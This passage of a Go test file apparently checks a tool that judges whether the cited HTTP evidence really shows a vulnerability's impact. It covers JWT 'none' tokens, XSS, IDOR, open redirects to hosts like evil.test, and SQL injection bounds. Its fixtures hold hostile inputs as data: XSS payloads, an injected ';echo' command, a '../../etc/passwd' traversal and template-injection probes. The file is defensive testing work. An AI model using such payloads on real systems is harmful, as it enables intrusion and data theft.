		{"a list of redirects is not the content", "CWE-347", impactDoubt, []citedExchange{anon, with("proof", none, 300, data)}},
		{"no token", "CWE-347", impactDoubt, []citedExchange{anon, cite("proof", at, 200, data)}},
		{"only the issued token opens the route", "CWE-347", impactDoubt, []citedExchange{anon, with("baseline", issued, 200, data), with("proof", none, 500, "oops")}},
		{"the request that was accepted sends no token", "CWE-347", impactDoubt, []citedExchange{with("baseline", issued+"x", 401, "bad token"), cite("proof", at, 200, data), with("proof", none, 500, "oops")}},

		{"refused", "CWE-347", impactRefuse, []citedExchange{anon, with("proof", none, 401, "Unauthorized")}},
		{"sent to the login", "CWE-347", impactRefuse, []citedExchange{cite("proof", at, 302, "", "Location", "/login", "req:Authorization", "Bearer "+none)}},
		{"sent to another step of the login", "CWE-347", impactDoubt, []citedExchange{cite("baseline", at, 302, "", "Location", "/login"), cite("proof", at, 302, "", "Location", "/login/otp?user=admin", "req:Authorization", "Bearer "+none)}},
		{"sent to the same login", "CWE-347", impactRefuse, []citedExchange{cite("baseline", at, 302, "", "Location", "/login"), cite("proof", at, 302, "", "Location", "/login", "req:Authorization", "Bearer "+none)}},
		{"a reset that worked", "CWE-347", impactDoubt, []citedExchange{post(cite("proof", "https://app.test/reset", 302, "", "Location", "/login?reset=ok"), "token="+none+"&password=x")}},
		{"a confirmed address", "CWE-347", impactDoubt, []citedExchange{cite("proof", "https://app.test/verify?token="+none, 302, "", "Location", "/login?verified=1")}},
		{"a refused token in the address", "CWE-347", impactRefuse, []citedExchange{cite("proof", "https://app.test/verify?token="+none, 401, "Unauthorized")}},
		{"forbidden", "CWE-347", impactRefuse, []citedExchange{cite("baseline", at, 403, "Forbidden"), with("proof", none, 403, "Forbidden")}},
		{"the token was read, its role is too low", "CWE-347", impactDoubt, []citedExchange{anon, with("proof", none, 403, "missing role")}},
		{"its role is too low, no control", "CWE-347", impactDoubt, []citedExchange{with("proof", none, 403, "missing role")}},
		{"a refused request without a token", "CWE-347", impactDoubt, []citedExchange{cite("proof", at, 401, "Unauthorized")}},
		{"the same token once refused", "CWE-347", impactDoubt, []citedExchange{with("baseline", none, 401, "x"), with("proof", none, 200, data)}},
		{"a broken token gets another refusal", "CWE-347", impactDoubt, []citedExchange{with("baseline", issued+"x", 401, "x"), with("proof", none, 403, "Forbidden")}},
		{"another refusal than without a token", "CWE-347", impactDoubt, []citedExchange{anon, with("proof", none, 403, "Forbidden")}},
		{"a request to log in that names a role", "CWE-347", impactRefuse, []citedExchange{anon, with("proof", none, 401, "Unauthorized, admin login")}},
		{"a broken token gets other words", "CWE-347", impactDoubt, []citedExchange{with("baseline", issued+"x", 401, "bad signature"), with("proof", none, 401, "no such user")}},
		{"a broken token gets the same words", "CWE-347", impactRefuse, []citedExchange{with("baseline", issued+"x", 401, "bad signature"), with("proof", none, 401, "bad signature")}},
		{"a request without a token gets other words", "CWE-347", impactRefuse, []citedExchange{anon, with("proof", none, 401, "bad signature")}},
		{"another proof gets other words", "CWE-347", impactRefuse, []citedExchange{with("proof", changed, 401, "bad signature"), with("proof", none, 401, "no algorithm")}},
		{"a broken token gets other words elsewhere", "CWE-347", impactRefuse, []citedExchange{cite("baseline", at+"/x", 401, "bad signature", "req:Authorization", "Bearer "+issued+"x"), with("proof", none, 401, "no such user")}},
		{"one was accepted", "CWE-347", impactOK, []citedExchange{anon, with("proof", changed, 401, "Unauthorized"), with("proof", none, 200, data)}},
		{"one of two refused requests sends no token", "CWE-347", impactDoubt, []citedExchange{cite("proof", at, 401, "Unauthorized"), with("proof", none, 401, "Unauthorized")}},
		{"two tokens refused in two ways", "CWE-347", impactRefuse, []citedExchange{with("proof", none, 401, "Unauthorized"), with("proof", changed, 403, "Forbidden")}},
		{"another route refuses in another way", "CWE-347", impactRefuse, []citedExchange{cite("baseline", "https://app.test/other", 403, "Forbidden"), with("proof", none, 401, "Unauthorized")}},
		{"refused, the issued token opens the route", "CWE-347", impactRefuse, []citedExchange{with("baseline", issued, 200, data), with("proof", none, 401, "Unauthorized")}},
		{"control with another method", "CWE-347", impactDoubt, []citedExchange{post(anon, ""), with("proof", none, 200, data)}},
		{"control on another host", "CWE-347", impactDoubt, []citedExchange{cite("baseline", "https://www.app.test/api/me", 401, "Unauthorized"), with("proof", none, 200, data)}},
		{"only a baseline", "CWE-347", impactDoubt, []citedExchange{anon}},
	})
	if v := judgeJWT([]citedExchange{with("baseline", issued, 200, data), with("proof", none, 200, data)}); !strings.Contains(v.doubt, "hold no control") {
		t.Errorf("the doubt about two accepted tokens: %q", v.doubt)
	}
	if v := judgeJWT([]citedExchange{anon, cite("proof", at, 200, data)}); !strings.Contains(v.doubt, "sends a JSON Web Token") {
		t.Errorf("the doubt about a request without a token: %q", v.doubt)
	}
	v := judgeJWT([]citedExchange{with("baseline", issued+"x", 401, "bad token"), cite("baseline", at, 200, data), with("proof", none, 200, data), cite("baseline", at, 200, `{"name":"bob"}`)})
	if !strings.Contains(v.doubt, "may be public") {
		t.Errorf("the doubt about a public route: %q", v.doubt)
	}
}

func TestImpactXSSRendering(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/s?q=%3Csvg+onload%3Dalert(1)%3E"
	const raw, enc = `<svg onload=alert(1)>`, `&lt;svg onload=alert(1)&gt;`
	html := func(role, body string) citedExchange { return cite(role, at, 200, body, "Content-Type", "text/html") }
	typed := func(role, mediaType string) citedExchange {
		return cite(role, at, 200, "q="+raw, "Content-Type", mediaType)
	}
	calls := func(n int) citedExchange {
		sent := "<b>" + strings.Repeat("f(0);", n)
		return cite("proof", "https://app.test/s?q="+url.QueryEscape(sent), 200, "<p>"+template.HTMLEscapeString(sent)+"</p>", "Content-Type", "text/html")
	}
	runImpactTests(t, []impactTest{
		{"markup in a page", "XSS", impactOK, []citedExchange{html("proof", "<p>"+raw+"</p>")}},
		{"xhtml", "XSS", impactOK, []citedExchange{typed("proof", "application/xhtml+xml; charset=utf-8")}},
		{"svg", "XSS", impactOK, []citedExchange{typed("proof", "image/svg+xml")}},
		{"no media type", "XSS", impactOK, []citedExchange{cite("proof", at, 200, raw)}},
		{"two media types", "XSS", impactOK, []citedExchange{cite("proof", at, 200, raw, "Content-Type", "text/plain", "Content-Type", "text/html")}},
		{"payload without a tag", "XSS", impactOK, []citedExchange{cite("proof", `https://app.test/s?q="onfocus=alert(1)+`, 200, `<input value=""onfocus=alert(1) ">`, "Content-Type", "text/html")}},
		{"payload of another request", "Stored XSS", impactOK, []citedExchange{cite("proof", "https://app.test/profile", 200, "<p>"+raw+"</p>", "Content-Type", "text/html")}},

		{"json", "XSS", impactRefuse, []citedExchange{typed("proof", "application/json")}},
		{"plain text", "Reflected XSS", impactRefuse, []citedExchange{typed("proof", "text/plain; charset=utf-8")}},
		{"json, stored", "Stored XSS", impactDoubt, []citedExchange{typed("proof", "application/json")}},
		{"json, DOM", "DOM XSS", impactDoubt, []citedExchange{typed("proof", "application/json")}},
		{"json, a page is cited too", "XSS", impactDoubt, []citedExchange{typed("proof", "application/json"), html("supporting", "<p>x</p>")}},
		{"json, the normal page is cited too", "XSS", impactDoubt, []citedExchange{html("baseline", "<p>x</p>"), typed("proof", "application/json")}},
		{"json, another page is empty", "XSS", impactRefuse, []citedExchange{typed("proof", "application/json"), html("supporting", "")}},
		{"json, another answer is no page", "XSS", impactRefuse, []citedExchange{typed("proof", "application/json"), typed("supporting", "text/plain")}},
		{"json, a script is cited too", "XSS", impactDoubt, []citedExchange{typed("proof", "application/json"), typed("supporting", "application/javascript")}},
		{"json and a page", "XSS", impactOK, []citedExchange{typed("proof", "application/json"), html("proof", raw)}},
		{"json of a request that stores", "XSS", impactDoubt, []citedExchange{post(typed("proof", "application/json"), "a=1")}},
		{"json with the payload of another request", "XSS", impactDoubt, []citedExchange{cite("proof", "https://app.test/api/comments", 200, `["`+raw+`"]`, "Content-Type", "application/json")}},
		{"script", "XSS", impactDoubt, []citedExchange{typed("proof", "application/javascript")}},
		{"script and json", "XSS", impactDoubt, []citedExchange{typed("proof", "application/javascript"), typed("proof", "application/json")}},
		{"pdf", "XSS", impactDoubt, []citedExchange{typed("proof", "application/pdf")}},

		{"encoded text", "XSS", impactRefuse, []citedExchange{html("proof", "<p>"+enc+"</p>")}},
		{"encoded text, stored", "Stored XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+"</p>")}},
		{"encoded text, another page", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+"</p>"), html("supporting", "x")}},
		{"encoded text and a script", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+"</p>"), typed("proof", "text/javascript")}},
		{"encoded text and data", "XSS", impactRefuse, []citedExchange{html("proof", "<p>"+enc+"</p>"), typed("proof", "application/json")}},
		{"encoded text, a script is cited too", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+"</p>"), typed("supporting", "text/javascript")}},
		{"encoded text, data is cited too", "XSS", impactRefuse, []citedExchange{html("proof", "<p>"+enc+"</p>"), typed("supporting", "application/json")}},
		{"encoded text, the normal page", "XSS", impactRefuse, []citedExchange{html("baseline", "x"), html("proof", "<p>"+enc+"</p>")}},
		{"encoded text, another page and the normal one", "XSS", impactDoubt, []citedExchange{html("supporting", "x"), html("baseline", "x"), html("proof", "<p>"+enc+"</p>")}},
		{"encoded text, a header with quotes", "XSS", impactRefuse, []citedExchange{cite("proof", at, 200, "<p>"+enc+"</p>", "Content-Type", "text/html", "req:X-Tag", `"a"`)}},
		{"encoded text of a request that is too long to compare", "XSS", impactOK, []citedExchange{cite("proof", at+strings.Repeat("&a=1", 300), 200, "<p>"+enc+"</p>", "Content-Type", "text/html")}},
		{"encoded text after storing", "XSS", impactDoubt, []citedExchange{post(html("proof", "<p>"+enc+"</p>"), "a=1")}},
		{"encoded in an attribute", "XSS", impactDoubt, []citedExchange{html("proof", `<a href="/`+enc+`">x</a>`)}},
		{"encoded in a script", "XSS", impactDoubt, []citedExchange{html("proof", "<script>q='"+enc+"'</script>")}},
		{"encoded, the page has a script", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+"</p><SCRIPT src=/a.js></SCRIPT>")}},
		{"encoded, the page has a handler", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+`</p><b class="x" onclick = "f()">x</b>`)}},
		{"encoded, the page has a link that runs", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+`</p><a href="javascript:f()">x</a>`)}},
		{"encoded twice, the first page reads its address", "XSS", impactDoubt, []citedExchange{html("proof", "<p>"+enc+"</p><script>f(location.search)</script>"), html("proof", "<p>"+enc+"</p>")}},
		{"encoded, and what it calls beside it", "XSS", impactOK, []citedExchange{html("proof", "<p>"+enc+"</p><img onerror=alert(1)>")}},
		{"encoded, and the second call beside it", "XSS", impactOK, []citedExchange{cite("proof", "https://app.test/s?q=%3Csvg+onload%3Da(1),alert(2)%3E", 200, "<p>&lt;svg onload=a(1),alert(2)&gt;</p><img onerror=alert(2)>", "Content-Type", "text/html")}},
		{"encoded, with more calls than are looked for", "XSS", impactOK, []citedExchange{calls(maxImpactCalls)}},
		{"encoded, with as many calls as are looked for", "XSS", impactRefuse, []citedExchange{calls(maxImpactCalls - 1)}},
		{"encoded and raw", "XSS", impactOK, []citedExchange{html("proof", "<p>"+enc+"</p>"+raw)}},
		{"encoded once, raw in another proof", "XSS", impactOK, []citedExchange{html("proof", "<p>"+enc+"</p>"), html("proof", raw)}},
		{"one value is encoded, another needs no tag", "XSS", impactOK, []citedExchange{cite("proof", at+"&r=%22onfocus%3D1", 200, "<p>"+enc+"</p>", "Content-Type", "text/html")}},
		{"one value is encoded, another ends a string", "XSS", impactOK, []citedExchange{cite("proof", at+"&r=%27-x-%27", 200, "<p>"+enc+"</p>", "Content-Type", "text/html")}},
		{"one value is encoded, another ends a template string", "XSS", impactOK, []citedExchange{cite("proof", at+"&r=%60-x-%60", 200, "<p>"+enc+"</p>", "Content-Type", "text/html")}},
		{"one value is encoded, another is a script address", "XSS", impactOK, []citedExchange{cite("proof", at+"&r=JavaScript:x", 200, "<p>"+enc+"</p>", "Content-Type", "text/html")}},
		{"one value in an attribute, another is text", "XSS", impactDoubt, []citedExchange{cite("proof", at+"&r=%3Cimg+src%3Dx%3E", 200, `<a title="`+enc+`">x</a><p>&lt;img src=x&gt;</p>`, "Content-Type", "text/html")}},
		{"one value is encoded, another is not", "XSS", impactOK, []citedExchange{cite("proof", at+"&r=%3Cimg+src%3Dx%3E", 200, "<p>"+enc+"</p><img src=x>", "Content-Type", "text/html")}},
		{"one value is text, another in an attribute", "XSS", impactDoubt, []citedExchange{cite("proof", at+"&r=%3Cimg+src%3Dx%3E", 200, "<p>"+enc+`</p><a title="&lt;img src=x&gt;">x</a>`, "Content-Type", "text/html")}},
		{"not repeated", "XSS", impactOK, []citedExchange{html("proof", "<p>hello</p>")}},
		{"encoded, and a handler without a call", "XSS", impactOK, []citedExchange{cite("proof", "https://app.test/s?q=%3Cimg+src%3Dx+onerror%3Dalert%60x%60%3E", 200, "<title>&lt;img src=x onerror=alert`x`&gt;</title><img src=\"x\" onerror=\"alert`x`\">", "Content-Type", "text/html")}},
		{"encoded, and written again by a filter", "XSS", impactOK, []citedExchange{html("proof", "<title>"+enc+`</title><svg onload="alert(1)">`)}},
	})
	for _, script := range []string{"location.hash", "new URLSearchParams(x)", "document.URL", "document.documentURI", "document.baseURI", "document . referrer", "document.cookie", "window.name"} {
		if v := judgeXSS([]citedExchange{html("proof", "<p>"+enc+"</p><script>f("+script+")</script>")}, false, false); v.doubt == "" {
			t.Errorf("a page that reads %s: %+v", script, v)
		}
	}
	for mediaType, want := range map[string]string{
		"Text/HTML; charset=utf-8": shownAsPage, "text/xml": shownAsPage, "application/xml": shownAsPage, "application/atom+xml": shownAsPage,
		"html": shownAsPage, "*/*": shownAsPage, "application/unknown": shownAsPage,
		"application/json": shownAsText, "text/json": shownAsText, "application/problem+json": shownAsText, "text/plain": shownAsText, "text/csv": shownAsText,
		"text/css": shownAsText, "image/png": shownAsText, "application/pdf": shownAsOther, "text/javascript": shownAsOther,
	} {
		if got := typed("proof", mediaType).shownAs(); got != want {
			t.Errorf("%s is shown as %s, want %s", mediaType, got, want)
		}
	}
}

func TestImpactAccessPairs(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/api/orders/7"
	const alice = `{"id":7,"owner":"alice","email":"alice@app.test","total":"88.10","street":"North Road 5"}`
	const bob = `{"id":7,"owner":"bobby","email":"bob@app.test","total":"12.00","street":"South Lane 9"}`
	as := func(role, who string, status int, body string) citedExchange {
		x := cite(role, at, status, body, "Content-Type", "application/json")
		x.ID = "x-" + role
		if who != "" {
			x.Headers = []traffic.HARHeader{{Name: "Cookie", Value: "session=" + who}}
		}
		return x
	}
	owner := as("baseline", "alice", 200, alice)
	page := func(role, who, body string) citedExchange { return as(role, who, 200, body) }
	changing := func(x citedExchange) citedExchange { x.Method = "PUT"; return x }
	asking := func(x citedExchange) citedExchange { x.Body = []byte(`{"id":9}`); return x }
	const news = `{"headline":"rain in the north","text":"it rains since monday"}`
	at2 := func(x citedExchange) citedExchange { x.URL = "https://app.test/api/news"; return x }
	runImpactTests(t, []impactTest{
		{"the owner's data", "IDOR", impactOK, []citedExchange{owner, as("proof", "mallory", 200, alice)}},
		{"cited the other way round", "IDOR", impactOK, []citedExchange{as("proof", "mallory", 200, alice), owner}},
		{"the owner's data, not for everybody", "IDOR", impactOK, []citedExchange{owner, as("supporting", "", 401, "x"), as("proof", "mallory", 200, alice)}},
		{"own data, and the owner's data for a third account", "IDOR", impactOK, []citedExchange{owner, as("proof", "mallory", 200, strings.Replace(bob, `"id":7`, `"id":9`, 1)), as("proof", "eve", 200, alice)}},
		{"nothing in common", "IDOR", impactDoubt, []citedExchange{page("baseline", "alice", "<h1>North orders pending</h1>"), page("proof", "mallory", "<p>welcome stranger</p>")}},
		{"own data", "IDOR", impactDoubt, []citedExchange{owner, as("proof", "mallory", 200, strings.Replace(bob, `"id":7`, `"id":9`, 1))}},
		{"public data", "IDOR", impactDoubt, []citedExchange{owner, as("supporting", "", 200, alice), as("proof", "mallory", 200, alice)}},
		{"refused in the text", "IDOR", impactDoubt, []citedExchange{owner, as("proof", "mallory", 200, `{"error":"access denied"}`)}},
		{"a list that everybody may have", "IDOR", impactOK, []citedExchange{at2(as("baseline", "alice", 200, news)), at2(as("proof", "mallory", 200, news))}},
		{"a change", "IDOR", impactOK, []citedExchange{changing(owner), changing(as("proof", "mallory", 200, `{"ok":true}`))}},
		{"some of the owner's data", "IDOR", impactOK, []citedExchange{owner, as("proof", "mallory", 200, strings.Replace(bob, "South Lane 9", "North Road 5", 1))}},
		{"answers too short to compare", "IDOR", impactOK, []citedExchange{as("baseline", "alice", 200, `{"a":1}`), as("proof", "mallory", 200, `{"a":2}`)}},
		{"the owner got an error", "IDOR", impactOK, []citedExchange{as("baseline", "alice", 500, `{"detail":"try again in some minutes"}`), as("proof", "mallory", 200, alice)}},
		{"the other account finds nothing", "IDOR", impactOK, []citedExchange{owner, as("proof", "mallory", 404, `{"error":"no such order"}`)}},
		{"another method", "IDOR", impactOK, []citedExchange{owner, changing(as("proof", "mallory", 200, `{"state":"changed"}`))}},
		{"another object in the body", "IDOR", impactOK, []citedExchange{owner, asking(as("proof", "mallory", 200, bob))}},
		{"the same data on another page without an account", "IDOR", impactOK, []citedExchange{owner, at2(as("supporting", "", 200, alice)), as("proof", "mallory", 200, alice)}},
		{"other data without an account", "IDOR", impactOK, []citedExchange{owner, as("supporting", "", 200, news), as("proof", "mallory", 200, alice)}},
		{"two objects of one account", "IDOR", impactOK, []citedExchange{cite("baseline", "https://app.test/api/orders/6", 200, bob, "req:Cookie", "session=mallory"), as("proof", "mallory", 200, alice)}},
	})
	v := judgeAccess([]citedExchange{owner, as("supporting", "", 200, alice), as("proof", "mallory", 200, alice)})
	if !strings.HasPrefix(v.doubt, "x-proof is what x-supporting gets without an account") {
		t.Errorf("the doubt about public data: %q", v.doubt)
	}
	if v = judgeAccess([]citedExchange{as("proof", "mallory", 200, `{"error":"access denied"}`), owner}); !strings.HasPrefix(v.doubt, "x-proof refuses the access in its text") {
		t.Errorf("the doubt about a refusal cited first: %q", v.doubt)
	}
}

func TestImpactRedirectShown(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/go?next=https%3A%2F%2Fevil.test%2Fa"
	runImpactTests(t, []impactTest{
		{"to the host of the request", "Open redirect", impactShown, []citedExchange{cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"to a sibling", "Open redirect", impactOK, []citedExchange{cite("proof", "https://www.evil.test/go?next=https%3A%2F%2Fid.evil.test%2Fa", 302, "", "Location", "https://id.evil.test/a")}},
		{"to a host that only a header names", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go", 302, "", "Location", "https://evil.test/a", "req:Referer", "https://evil.test/")}},
		{"to a host that nothing names", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go", 302, "", "Location", "https://evil.test/a")}},
		{"always the same partner", "Open redirect", impactOK, []citedExchange{cite("proof", at, 302, "", "Location", "https://partner.test/a")}},
		{"in the page", "Open redirect", impactOK, []citedExchange{cite("proof", at, 200, "<script>location='//evil.test'</script>")}},
		{"one of two", "Open redirect", impactShown, []citedExchange{cite("proof", at, 302, "", "Location", "/home"), cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"without a scheme, with backslashes", "Open redirect", impactShown, []citedExchange{cite("proof", `https://app.test/go?next=%5C%5CEVIL.test%5Ca`, 302, "", "Location", "//evil.test/a")}},
		{"the normal request goes there too", "Open redirect", impactOK, []citedExchange{cite("baseline", "https://app.test/go", 302, "", "Location", "https://evil.test/"), cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"the normal request goes elsewhere", "Open redirect", impactShown, []citedExchange{cite("baseline", "https://app.test/go", 302, "", "Location", "https://sso.test/"), cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"to a host that can be allowed", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go?next=https%3A%2F%2Fpartner.test%2Fa", 302, "", "Location", "https://partner.test/a")}},
		{"to an example host", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go?next=https%3A%2F%2Fclient.example.com%2Fa", 302, "", "Location", "https://client.example.com/a")}},
		{"to a test host of an example domain", "Open redirect", impactShown, []citedExchange{cite("proof", "https://app.test/go?next=https%3A%2F%2Fevil.example%2Fa", 302, "", "Location", "https://evil.example/a")}},
		{"the normal request goes there too, in other letters", "Open redirect", impactOK, []citedExchange{cite("baseline", "https://app.test/go", 302, "", "Location", "https://EVIL.test/"), cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"the normal page is no redirect", "Open redirect", impactShown, []citedExchange{cite("baseline", "https://app.test/go", 200, "x", "Location", "https://evil.test/"), cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"a supporting request goes there too", "Open redirect", impactShown, []citedExchange{cite("supporting", "https://app.test/go", 302, "", "Location", "https://evil.test/"), cite("proof", at, 302, "", "Location", "https://evil.test/a")}},
		{"named in the path", "Open redirect", impactShown, []citedExchange{cite("proof", "https://app.test/go/https%3A%2F%2Fevil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
		{"beside words of the path", "Open redirect", impactShown, []citedExchange{cite("proof", "https://app.test/api/v2/Account/go-to.php?next=https%3A%2F%2Fevil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
		{"beside a signature in the path", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go/9f8e7d6c?next=https%3A%2F%2Fevil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
		{"beside a signature of small letters", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go/qwertyuiopasdfgh?next=https%3A%2F%2Fevil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
		{"beside a code of large and small letters", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go/aBxPoU?next=https%3A%2F%2Fevil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
		{"beside an account in the path", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/42/go?next=https%3A%2F%2Fevil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
		{"named twice", "Open redirect", impactShown, []citedExchange{cite("proof", at+"&back=//evil.test/", 302, "", "Location", "https://evil.test/a")}},
		{"with a word", "Open redirect", impactOK, []citedExchange{cite("proof", at+"&client=shop", 302, "", "Location", "https://evil.test/a")}},
		{"with a signature", "Open redirect", impactOK, []citedExchange{cite("proof", at+"&h=9f8e7d6c", 302, "", "Location", "https://evil.test/a")}},
		{"with a cookie", "Open redirect", impactOK, []citedExchange{cite("proof", at, 302, "", "Location", "https://evil.test/a", "req:Cookie", "leave=1")}},
		{"from the site itself", "Open redirect", impactOK, []citedExchange{cite("proof", at, 302, "", "Location", "https://evil.test/a", "req:Referer", "https://app.test/post/7")}},
		{"with a host for a proxy", "Open redirect", impactOK, []citedExchange{cite("proof", at, 302, "", "Location", "https://evil.test/a", "req:X-Forwarded-Host", "evil.test")}},
		{"with the headers of a browser", "Open redirect", impactShown, []citedExchange{cite("proof", at, 302, "", "Location", "https://evil.test/a", "req:User-Agent", "Mozilla/5.0 (X11; Linux x86_64)", "req:Accept", "text/html")}},
		{"to a sibling, with a port", "Open redirect", impactOK, []citedExchange{cite("proof", "https://www.example.com:8443/go?next=https%3A%2F%2Fid.example.com%2Fa", 302, "", "Location", "https://id.example.com/a")}},
		{"to a host that is only a part of the value", "Open redirect", impactOK, []citedExchange{cite("proof", "https://app.test/go?next=https%3A%2F%2Fa.evil.test%2Fa", 302, "", "Location", "https://evil.test/a")}},
	})
}

// Only a host that nobody allows proves that every host is.
func TestImpactRedirectTestHosts(t *testing.T) {
	t.Parallel()
	for host, want := range map[string]string{
		"evil.test": impactShown, "attacker.test": impactShown, "malicious.test": impactShown, "hacker.test": impactShown, "evil.example.com": impactShown,
		"www.evil.test": impactShown, "EVIL.test": impactShown, "a-b.evil.test": impactShown, "evil.example.net": impactShown, "evil.example.org": impactShown, "evil.c0m": impactOK,
		"not-evil.test": impactOK, "evil-site.test": impactOK, "evil": impactOK, "attacker.shops.test": impactOK, "hacker-news.site.test": impactOK, "devil.test": impactOK, "example.com": impactOK, "client.example.com": impactOK, "partner.test": impactOK,
	} {
		runImpactTests(t, []impactTest{{host, "Open redirect", want, []citedExchange{cite("proof", "https://app.test/go?next=https%3A%2F%2F"+host+"%2F", 302, "", "Location", "https://"+host+"/")}}})
	}
}

// A verdict goes to the model and into the report: no text of the target and
// nothing that a request sent.
func TestImpactVerdictsHoldNoTargetText(t *testing.T) {
	t.Parallel()
	const canary = "s3cr3tCanary"
	at := "https://app.test/" + canary + "?q=" + canary + "%27%3Cb%3E"
	bodies := []string{canary, "<p>" + canary + "&#39;&lt;b&gt;</p>", ""}
	for _, class := range []string{"SQL injection", "SSTI", "RCE", "LFI", "SSRF", "XXE", "CWE-347", "Race condition", "XSS", "IDOR", "Open redirect"} {
		for _, status := range []int{200, 302, 401, 403, 404, 500} {
			for _, body := range bodies {
				v := impactJudge(db.RecordFindingInput{VulnClass: class, Name: "x"})([]citedExchange{
					cite("baseline", at+"1", 200, body, "req:Cookie", "a="+canary, "X-A", canary),
					cite("proof", at, status, body, "req:Authorization", "Bearer "+canary, "Location", "/"+canary)})
				if strings.Contains(v.refuse+v.doubt, canary) {
					t.Errorf("%s, status %d: %+v", class, status, v)
				}
			}
		}
	}
}

// More than the bounds is not judged, and what is within them is judged fast.
func TestImpactBounds(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/items?id="
	base := ImpactExchange{"baseline", cite("", at+"1", 200, "chair").AccessExchange}
	one := ImpactExchange{"proof", cite("", at+"1%27", 500, sqlErr).AccessExchange}
	shown := func(cited []ImpactExchange) bool {
		_, ok := ImpactShown("SQL injection", "x", append([]ImpactExchange{base}, cited...))
		return ok
	}
	many := func(n int) (out []ImpactExchange) {
		for range n - 1 {
			out = append(out, one)
		}
		return out
	}
	if !shown(many(maxImpactRefs)) || shown(many(maxImpactRefs+1)) {
		t.Error("the number of exchanges is not bounded")
	}
	large := one
	large.Answer.Body = append([]byte(strings.Repeat("a b ", maxImpactBytes/4)), one.Answer.Body...)
	if shown([]ImpactExchange{large}) {
		t.Error("the size of the exchanges is not bounded")
	}
	exact := one
	exact.Answer.Body = append([]byte(strings.Repeat(" ", maxImpactBytes-base.size()-one.size())), one.Answer.Body...)
	if !shown([]ImpactExchange{exact}) {
		t.Error("the largest exchanges are not judged")
	}
	if _, ok := ImpactShown("SQL injection", "x", nil); ok {
		t.Error("no exchange proves something")
	}
	stream := one
	stream.Answer.Headers = []traffic.HARHeader{{Name: "Content-Type", Value: "text/event-stream; charset=utf-8"}}
	switched := one
	switched.Answer.Status = 101
	cut := one
	cut.Answer.Whole = false
	for _, x := range []ImpactExchange{stream, switched, cut} {
		if impactReadable(x.AccessExchange) || shown([]ImpactExchange{x}) {
			t.Errorf("an answer that is not there as a whole was judged: %d", x.Answer.Status)
		}
	}

	// The pages of a template are compared for as many exchanges as a replay sends.
	template := func(n int) bool {
		cited := []ImpactExchange{{"baseline", cite("", at+"bob", 200, "Hello bob").AccessExchange}}
		for range n - 1 {
			cited = append(cited, ImpactExchange{"proof", cite("", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114").AccessExchange})
		}
		_, ok := ImpactShown("SSTI", "x", cited)
		return ok
	}
	if !template(maxImpactSplit) || template(maxImpactSplit+1) {
		t.Error("the number of compared pages is not bounded")
	}

	// A request that was not compared completely must not be refused.
	fields := func(n int, value string) string {
		var b strings.Builder
		for i := range n {
			fmt.Fprintf(&b, "&p%d=%s%d", i, value, i)
		}
		return b.String()
	}
	for name, tc := range map[string]struct{ more, want string }{
		"few values":          {fields(20, "abcde%27"), impactRefuse},
		"many values":         {fields(300, "a"), impactDoubt},
		"the most payloads":   {fields(maxImpactPayloads, "abcde%27"), impactRefuse},
		"the largest payload": {"&p=%27" + strings.Repeat("a", maxImpactPayload-1), impactRefuse},
		"many payloads":       {fields(maxImpactPayloads+1, "abcde%27"), impactDoubt},
		"one large payload":   {"&p=%27" + strings.Repeat("a", maxImpactPayload), impactDoubt},
	} {
		v := judgeSQLi([]citedExchange{cite("proof", at+"1%27"+tc.more, 403, "Forbidden")}, false)
		if got := impactOutcome(t, name, v); got != tc.want {
			t.Errorf("%s: %s, want %s", name, got, tc.want)
		}
	}

	var heavy []citedExchange
	for i := range 24 {
		x := cite("proof", at+strconv.Itoa(i)+"%27+AND+%271%27=%27"+strconv.Itoa(i), 200, strings.Repeat("word"+strconv.Itoa(i)+" <b>x</b> ", 500))
		heavy = append(heavy, x)
	}
	for _, class := range []string{"SQL injection", "SSTI", "RCE", "LFI", "SSRF", "CWE-347", "XSS", "IDOR"} {
		start := time.Now()
		impactJudge(db.RecordFindingInput{VulnClass: class, Name: "x"})(heavy)
		took := time.Since(start)
		t.Logf("%s: %s", class, took)
		if took > 20*time.Second {
			t.Errorf("%s took %s", class, took)
		}
	}
}

// A request that was not compared completely is not refused by any class.
func TestImpactIncompleteRequestIsNotRefused(t *testing.T) {
	t.Parallel()
	long := "&p=%27" + strings.Repeat("a", maxImpactPayload)
	for _, tc := range []struct {
		class, url, body string
		status           int
	}{
		{"SQL injection", "https://app.test/a?q=1%27", "Forbidden", 403},
		{"SSTI", "https://app.test/a?q=%7B%7B7*7%7D%7D", "Hello {{7*7}}", 200},
		{"RCE", "https://app.test/a?q=10.0.0.1%3Becho+kq7wz3m", "bad host 10.0.0.1;echo kq7wz3m", 200},
		{"LFI", "https://app.test/a?q=../../etc/passwd", "", 404},
	} {
		runImpactTests(t, []impactTest{
